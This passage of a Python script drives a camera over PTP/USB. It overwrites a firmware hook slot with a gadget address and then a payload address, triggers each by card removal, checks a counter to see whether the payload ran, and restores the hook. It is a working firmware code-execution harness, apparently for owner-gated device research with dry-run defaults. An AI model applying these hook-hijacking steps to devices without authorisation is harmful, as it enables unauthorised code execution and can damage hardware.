        state["hook_dirty"] = True      # dirty until a read-back proves otherwise
        code, _ = link.write16(HOOK_OFF, words)
        code2, params = link.read16(HOOK_OFF)
        ok = code == 0x2001 and code2 == 0x2001 and list(params[1:5]) == list(words)
        state["hook_dirty"] = not ok
        return ok

    def restore() -> bool:
        ok = write_hook(FAMILY)
        log("RESTORE +0x890 hook family: "
            + ("PASS - read back as the installed family" if ok else
               "FAIL - the slot did not read back as the installed family"))
        return ok

    def install(target: int, label: str) -> bool:
        ok = write_hook(hook_block(target))
        log(f"{label}: {'installed' if ok else 'FAILED'}")
        return ok

    def read_heads():
        code, params = link.read16(0x121A)
        if code != 0x2001 or len(params) != 5:
            return None
        return params[1], params[2]

    def read_payload():
        c1, p1 = link.read16(PLACE_OFF)
        c2, p2 = link.read16(PLACE_OFF + 0x10)
        if c1 != 0x2001 or c2 != 0x2001 or len(p1) != 5 or len(p2) != 5:
            return None
        return list(p1[1:5]) + list(p2[1:5])

    def payload_ok(label: str, exempt_counter: bool = False) -> bool:
        got = read_payload()
        if not payload_image_ok(got, exempt_counter):
            log(f"ABORT: {label}: the payload bytes are not the A6 image")
            return False
        return True

    def read_counter():
        code, params = link.read16(PLACE_OFF + 0x1C)
        if code != 0x2001 or len(params) != 5:
            return None
        return params[1]

    def heads_moved(pre, post) -> bool:
        return pre is not None and post is not None and pre != post

    # -- P0 baseline (unchanged T-236 structure) ------------------------------
    code, params = link.read16(HOOK_OFF)
    if code != 0x2001 or list(params[1:5]) != FAMILY:
        log("ABORT: the baseline hook block is not the installed family")
        return 10
    first = read_payload()
    heads0 = read_heads()
    second = read_payload()
    if first is None or second is None or first != second:
        log(f"ABORT: the placement is not stable (first={first}, second={second})")
        return 11
    log(f"placement stable: {' '.join(f'{w:08X}' for w in first)}")

    # -- P1 the shim (unchanged) ---------------------------------------------
    code, _ = link.write16(PLACE_OFF, PAYLOAD_WORDS[0:4])
    code2, _ = link.write16(PLACE_OFF + 0x10, PAYLOAD_WORDS[4:8])
    if code != 0x2001 or code2 != 0x2001 or not payload_ok("write verify"):
        log("ABORT: payload write/verify failed")
        return 12
    log("payload written and verified")

    # -- P2 the merged pop: ONE invocation does DCCSW + ICIALLU ---------------
    if not install(MERGED_GADGET, f"merged gadget {MERGED_GADGET:#010x}"):
        return 20
    heads_pre = read_heads()
    log(f"pre-merged-pop heads: {heads_pre}")
    _pause("OWNER: remove the card now (card-OUT); the merged pop runs DCCSW then ICIALLU",
           link, confirm)
    heads_post = read_heads()
    log(f"post-merged-pop heads: {heads_post}")
    if not heads_moved(heads_pre, heads_post):
        log(f"ABORT: the heads did not move at the merged pop (pre={heads_pre}, "
            f"post={heads_post}) - the merged invocation did not run, so no free "
            "happened; the hook was not proven")
        if not restore():
            log("ABORT: the hook restore after the no-free abort failed - do NOT reseat "
                "until the +0x890 slot is verified restored")
            return 30
        return 21
    if not payload_ok("merged post-pop"):
        if not restore():
            return 30
        return 22
    merged_counter = read_counter()
    log(f"merged post-pop counter: "
        f"{'read failed' if merged_counter is None else hex(merged_counter)} "
        f"(must stay the seed {COUNTER_SEED:#x})")
    if merged_counter is not None and merged_counter != COUNTER_SEED:
        log("ABORT: the counter moved during the merged pop - the payload must not "
            "have run (the hook never held the shim)")
        if not restore():
            return 30
        return 23
    if not restore():
        log("ABORT: restore after the merged pop failed - do NOT reseat until the "
            "+0x890 slot is verified restored")
        return 30
    _pause("OWNER: reinsert the card; wait for the mount to settle", link, confirm)
    if not payload_ok("merged post-mount"):
        return 31

    # -- P3 the payload pop under the host shim -------------------------------
    if not payload_ok("pre-payload"):
        return 40
    if not install(PLACE_VA, "payload"):
        return 41
    heads_pre = read_heads()
    log(f"pre-payload-pop heads: {heads_pre}")
    _pause("OWNER: remove the card now (the payload should run)", link, confirm)
    counter = read_counter()
    log(f"COUNTER: {counter if counter is None else hex(counter)} (seed {COUNTER_SEED:#x})")
    log(result_line(counter))
    heads_post = read_heads()
    log(f"post-payload heads: {heads_post}")
    code, tail = link.read16(0x3F0)
    log(f"post-payload COLDDATA tail: "
        f"{tail[1] if code == 0x2001 and len(tail) == 5 else 'read failed'}")
    if not heads_moved(heads_pre, heads_post):
        log(f"ABORT: the heads did not move at the payload pop (pre={heads_pre}, "
            f"post={heads_post}) - the hook did not run")
        if not restore():
            return 50
        return 42
    if not payload_ok("payload post-pop", exempt_counter=True):
        if not restore():
            return 50
        return 43
    if not restore():
        log("ABORT: final restore failed - do NOT reseat until the hook is verified")
        return 50
    _pause("OWNER: reinsert the card", link, confirm)

    # -- P4 final reads -------------------------------------------------------
    counter = read_counter()
    log(f"final counter: {'read failed' if counter is None else hex(counter)}")
    log(result_line(counter))
    code, params = link.read16(HOOK_OFF)
    log(f"final hook block: "
        f"{' '.join(f'{w:08X}' for w in params[1:5]) if code == 0x2001 else 'read failed'}")
    if not payload_ok("final", exempt_counter=True):
        return 44
    return 0


def _cleanup(link: "Link", state: dict[str, bool], rc: int) -> int:
    """Restore-first cleanup.  Never exits silently on an unverified hook."""
    if state.get("hook_dirty"):
        log("cleanup: the +0x890 hook is dirty — attempting the family restore")
        old = link.retries
        link.retries = max(old, CLEANUP_RETRIES)
        try:
            ok = restore_hook(link)
        except LinkLost as exc:
            ok = False
            log(f"cleanup: the restore could not reach the camera: {exc}")
        except Exception as exc:
            ok = False
            log(f"cleanup: the restore attempt failed: {exc}")
        finally:
            link.retries = old
        state["hook_dirty"] = not ok
        if ok:
            log("cleanup: the installed hook family was restored and verified")
        else:
            log("WARNING: the hook could NOT be verified restored — the +0x890 slot may "
                "still hold a host target.  Do NOT reseat, power-cycle or re-run until "
                "the slot reads back as the installed family.")
            if rc == 0:
                rc = EXIT_CLEANUP_FAILED
    try:
        link.close_session()
    except Exception:
        pass
    link.close()
    return rc


def run_live(restore_only: bool, merged: bool = False) -> int:
    mod = _load_writer()
    link = Link(factory=mod.PtpUsb, port_reset=_usb_port_reset, log_fn=log)
    try:
        try:
            link.reconnect("startup: reset the port and open a fresh session")
        except LinkLost as exc:
            log(f"ABORT: cannot open the camera: {exc}")
            return 3
        if restore_only:
            try:
                if restore_hook(link):
                    log("restore: PASS")
                    return 0
                log("restore: CHECK MANUALLY")
                return 1
            except LinkLost as exc:
                log(f"ABORT: the restore could not reach the camera: {exc}")
                return 4
        return run_round(link, merged=merged)
    finally:
        try:
            link.close_session()
        except Exception:
            pass
        link.close()

def main() -> int:
    ap = argparse.ArgumentParser(description="T-236 payload round (owner-gated; dry-run default)")
    ap.add_argument("--plan", action="store_true", help="print every command; send nothing")
    ap.add_argument("--check-image", action="store_true", help="verify the payload bytes/SHA/literals")
    ap.add_argument("--merged", action="store_true",
                    help="select the T-241 two-pop variant (0x40002740, unreferenced code); "
                         "default is the validated three-pop round")
    ap.add_argument("--run", action="store_true", help="execute the live round (requires the gate flag)")
    ap.add_argument("--restore", action="store_true", help="write the installed hook family back")
    ap.add_argument("--i-understand-this-is-owner-gated", action="store_true",
                    help="required with --run/--restore: Phase B needs explicit owner approval")
    args = ap.parse_args()

    if args.plan or args.check_image:
        rc = 0
        if args.check_image:
            rc |= _check_image()
        if args.plan:
            rc |= plan_merged() if args.merged else plan()
        return rc
    if args.run or args.restore:
        if not args.i_understand_this_is_owner_gated:
            print("REFUSING: --run/--restore requires --i-understand-this-is-owner-gated")
            print("T-236 is static; Phase B needs an explicit owner go recorded on XHF-409.")
            return 2
        return run_live(args.restore and not args.run, merged=args.merged)
    ap.print_help()
    return 2

if __name__ == "__main__":
    sys.exit(main())
